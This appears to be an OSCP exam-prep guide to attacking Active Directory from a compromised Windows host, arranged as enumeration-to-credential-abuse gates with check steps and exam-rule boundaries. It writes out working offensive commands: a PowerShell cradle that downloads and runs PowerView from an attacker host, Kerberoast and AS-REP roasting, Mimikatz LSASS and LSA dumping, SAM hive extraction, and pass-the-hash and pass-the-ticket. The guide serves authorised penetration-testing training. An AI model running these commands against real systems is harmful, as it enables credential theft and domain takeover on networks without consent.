# AD by hand, from a Windows foothold — native → PowerView → Rubeus / Mimikatz

Start with the [AD methodology checklist](../notes-site/field-ad-methodology.html). This is the Windows-side command companion to the Kali manual. You have a shell on a domain-joined Windows host and want to enumerate
and move **from that host**, when you cannot or do not want to pivot everything back to NetExec. Three layers,
in order of what always works: **native** built-ins (no binary to drop) → **PowerView** (one script, read-only)
→ **Rubeus / Mimikatz** (credential material, on hosts you already own). Every step has a CHECK.

**OSCP boundary (read first).** Enumeration, AS-REP/Kerberoast requests, and dumping credentials on a host
where you are *already* admin are standard and allowed. Mimikatz, PowerView, Rubeus and `net`/`dsquery` are
allowed tools. **Not allowed:** forcing authentication to capture hashes (PrintSpooler / PetitPotam / a planted
`.scf`/`.lnk` + Responder = *poisoning*), NTLM **relay** (`ntlmrelayx`) and LLMNR/NBNS/mDNS poisoning
(Responder, mitm6). Spoofing/poisoning is banned; this pack conservatively avoids relay/coercion workflows rather than claiming every possible relay is explicitly banned. Metasploit/Meterpreter: one target only. Re-read the Exam Guide on exam week; a tool name
is never permission. The Kali manual is `field-ad-manual.html`; this page is the on-host mirror of it.

---

## GATE 0 — Who and where am I

```bat
whoami /all                                  :: SID, group SIDs, and privileges in one view
whoami /groups & whoami /priv
echo %USERDOMAIN% %USERNAME% %LOGONSERVER%   :: LOGONSERVER = the DC you authenticated to
set | findstr /i "domain logonserver"
klist                                        :: current Kerberos tickets; klist sessions for all logon sessions
hostname & ipconfig /all | findstr /i "DNS Domain Gateway"
net localgroup administrators                :: are YOU local admin here? (needed before any dump)
```

- **CHECK:** record your SID, the domain, the DC (`%LOGONSERVER%` without the `\\`), and whether you are local admin (`S-1-5-32-544` in `whoami /groups`, or your name in `net localgroup administrators`). Local admin here is the entry to GATE 3 dumping.

## GATE 1 — Domain inventory with built-ins only (no tool to drop)

```bat
net user /domain                             :: all domain users
net user <name> /domain                      :: one user: groups, last logon, password age
net group /domain                            :: all domain groups
net group "Domain Admins" /domain            :: and "Enterprise Admins", "Domain Computers"
net localgroup administrators /domain
net accounts /domain                         :: password policy and lockout threshold; no setting alone makes guessing safe
nltest /dclist:%USERDOMAIN%                  :: domain controllers
nltest /domain_trusts /all_trusts            :: trusts (another domain may be in scope)
setspn -T %USERDNSDOMAIN% -Q */*             :: every SPN = the Kerberoast target list, no tools needed
dsquery user -limit 0 & dsquery group        :: only on a DC or with RSAT installed
```

Pure-PowerShell directory search when `dsquery`/RSAT is absent (works as any domain user):

```powershell
([adsisearcher]'(objectCategory=user)').FindAll() | % { $_.Properties.samaccountname }
# Kerberoastable (users with an SPN):
([adsisearcher]'(&(objectCategory=user)(servicePrincipalName=*))').FindAll() | % { $_.Properties.samaccountname }
# AS-REP roastable (DONT_REQ_PREAUTH bit set):
([adsisearcher]'(&(objectCategory=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))').FindAll() | % { $_.Properties.samaccountname }
# Passwords sitting in descriptions:
([adsisearcher]'(&(objectCategory=user)(description=*))').FindAll() | % { "$($_.Properties.samaccountname) :: $($_.Properties.description)" }
```

- **CHECK:** read the lockout threshold and other controls from `net accounts` before considering any guessing; a zero/unknown threshold is not a safety guarantee. Record Domain Admins members, the SPN list (Kerberoast), the DONT_REQ_PREAUTH list (AS-REP), and every description — account descriptions often hold cleartext.

## GATE 2 — PowerView (one script, read-only, much richer)

Load it from a share or your HTTP host (hosting and running your own script is OSCP-legal):

```powershell
. .\PowerView.ps1          # or: IEX(New-Object Net.WebClient).DownloadString('http://<kali>/PowerView.ps1')
Get-Domain ; Get-DomainController ; Get-DomainPolicy
Get-DomainUser -SPN | select samaccountname               # Kerberoastable
Get-DomainUser -PreauthNotRequired | select samaccountname # AS-REP roastable
Get-DomainGroupMember 'Domain Admins' -Recurse | select MemberName
Get-DomainComputer | select dnshostname,operatingsystem
Find-LocalAdminAccess                                      # THE lateral map: where your token is local admin
Get-NetSession -ComputerName <dc> ; Get-NetLoggedon -ComputerName <host>   # where admins are logged in (hunting)
Invoke-ShareFinder -CheckShareAccess ; Find-InterestingDomainShareFile -Include *.ps1,*.config,*.xml
Get-DomainTrust ; Get-DomainTrustMapping
Find-InterestingDomainAcl -ResolveGUIDs | ? { $_.ActiveDirectoryRights -match 'GenericAll|WriteDacl|WriteOwner|ForceChangePassword|AllExtendedRights' }
Get-DomainObjectAcl -Identity 'Domain Admins' -ResolveGUIDs | ? { $_.ActiveDirectoryRights -match 'Generic|Write' }
```

- **CHECK:** `Find-LocalAdminAccess` output is your immediate lateral-movement list. An interesting ACE (GenericAll / WriteDacl / ForceChangePassword / AllExtendedRights) over a user, group or computer is a privilege edge you can abuse **without BloodHound** — see `ad.html#nav-dacl-bloodyad` for the exact abuse per right. Logged-on admins (Get-NetLoggedon) mark where a hunted credential lives in LSASS.

## GATE 3 — Credential material from the Windows side

Roast from Windows (no Kali needed to *request*; crack back on Kali):

```powershell
.\Rubeus.exe kerberoast /format:hashcat /outfile:kerb.txt     # service-account TGS hashes
.\Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt    # pre-auth-disabled AS-REP hashes
.\Rubeus.exe tgtdeleg                                         # a usable TGT for the current user, no admin needed
```

Dump **only on hosts where you are already admin** (legitimately compromised):

```text
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords            # plaintext / NT hashes / Kerberos keys in memory
mimikatz # sekurlsa::ekeys                     # AES keys for overpass-the-hash / PtK
mimikatz # lsadump::sam                         # local SAM hashes
mimikatz # lsadump::lsa /patch                  # LSA secrets (service account passwords, DPAPI)
```

**Practice-lab fallback only unless the exam necessity exception applies.** Saving and transferring registry hives downloads target files; the Exam Guide permits target-to-local downloads only when necessary to compromise the machine, and requires deletion after the objective. Do not run this as a routine collection step. If it is necessary and permitted, verify the target, privilege and cleanup:

```bat
reg save HKLM\SAM  %TEMP%\sam.hiv  & reg save HKLM\SYSTEM %TEMP%\sys.hiv & reg save HKLM\SECURITY %TEMP%\sec.hiv
:: only if necessary under the exam rule, transfer the files and parse on Kali: impacket-secretsdump -sam sam.hiv -system sys.hiv -security sec.hiv LOCAL
```

- **CHECK:** transfer roast hashes to Kali and crack (`hashcat -m 13100` Kerberoast, `-m 18200` AS-REP; all modes in the [cracking reference](field-cracking.html)). Every secret recovered → associate it with the actual account and store, then test justified assigned host/protocol pairs. Test a member local Administrator secret as a domain account on the DC **only when independent evidence supports that identity association**; a shared username is not enough. Cracking and heavy LSASS work belong on Kali; keep the Windows side to requesting and dumping.

## GATE 4 — Use a credential / ticket from Windows

```powershell
.\Rubeus.exe asktgt /user:<user> /rc4:<nthash> /ptt     # overpass-the-hash: NT hash -> TGT in memory
.\Rubeus.exe asktgt /user:<user> /aes256:<key> /ptt     # pass-the-key (AES, stealthier, same result)
.\Rubeus.exe ptt /ticket:<base64-or-path.kirbi>         # pass-the-ticket: inject an existing ticket
klist                                                    # CONFIRM the ticket is in the session before using it
```

```bat
runas /netonly /user:%USERDNSDOMAIN%\<user> cmd.exe      :: use a credential for network auth without validating it locally
winrs -r:<host> cmd.exe                                  :: remote exec over WinRM (or Enter-PSSession <host>)
```

- **CHECK:** `klist` shows the injected/requested ticket, then `whoami` / a dir of `\\<host>\C$` from the new context proves the identity works. For proof, open an interactive shell and capture `whoami ; ipconfig ; type <proof.txt>` in one screenshot.

---

## Windows-only fallback — from foothold to verified access

Use this sequence when Kali cannot reach the DC or a collector cannot run. It relies on the host's current route and domain context; each failed step has a different explanation.

| Step | Native first | If it fails | Confirm |
|---|---|---|---|
| Identify context | `whoami /all`, `ipconfig /all`, `echo %LOGONSERVER%`, `klist` | Check the current logon session and DNS suffix; a local token may have no domain reach | Current identity, DC name, DNS server, ticket cache and route recorded |
| Enumerate directory | `net user /domain`, `net group /domain`, `setspn -T %USERDNSDOMAIN% -Q */*` | Use the `[adsisearcher]` queries in Gate 1; PowerView in Gate 2 only after the script loads cleanly | Real users/groups/SPNs or the exact error, never an empty-output assumption |
| Find an edge | Read accessible shares and group membership; inspect relevant ACLs | Use PowerView's `Find-LocalAdminAccess`, `Get-DomainObjectAcl` and share functions with the assigned host list | Edge source, target object, effective right and one justified next test |
| Use a new identity | `runas /netonly` for network credentials, or the ticket commands in Gate 4 | Check `klist`, DNS/SPN, clock and the service's accepted auth method | Target accepts the identity; auth and admin are recorded separately |
| Reach the next host | `winrs` or `Enter-PSSession` only for an assigned host with observed WinRM and rights | Check WinRM service, network path, remoting policy and the exact error before switching transport | Remote `whoami`, target IP, interactive session and required proof path |

For a PowerShell remoting session, run `whoami; ipconfig` **inside the remote session** before reading the objective file. Capture the file contents and target IP in a legible screenshot; a local `klist`, accepted login or one-shot command is not proof of the required remote access. OffSec's [FAQ](https://help.offsec.com/hc/en-us/articles/4412170923924-OSCP-Exam-FAQ) says a PowerShell session can count as an interactive shell. Record the remote identity and original proof path for the report.

## Not on this page, and why

Forced-authentication coercion (PrintSpooler / PetitPotam / a planted `.scf` or `.lnk` with Responder), NTLM
**relay** (`ntlmrelayx`), and broadcast **poisoning** (Responder, mitm6) are omitted from this exam workflow. Spoofing/poisoning is banned; relay/coercion requires separate feature review and is conservatively avoided here. noPac / sAMAccountName spoofing (CVE-2021-42278/42287) is a CVE
exploit you may run manually if it breaks no restriction, but it is situational; confirm the current Exam
Guide before relying on it. Everything on this page stays inside enumeration, standard roasting, and dumping
on hosts you already own.

## Where this maps

Kali-side equivalent of every step: `field-ad-manual.html` · the scripts that automate it: `field-ad-scripts.html`
· ticket mechanics: `kerberos-workflows.html` · ACL-edge abuse per right: `ad.html#nav-dacl-bloodyad` ·
Mimikatz module detail: `mimikatz-reference.html` · the gate order and CHECK lines: `field-pre-exam-checklist.html`.
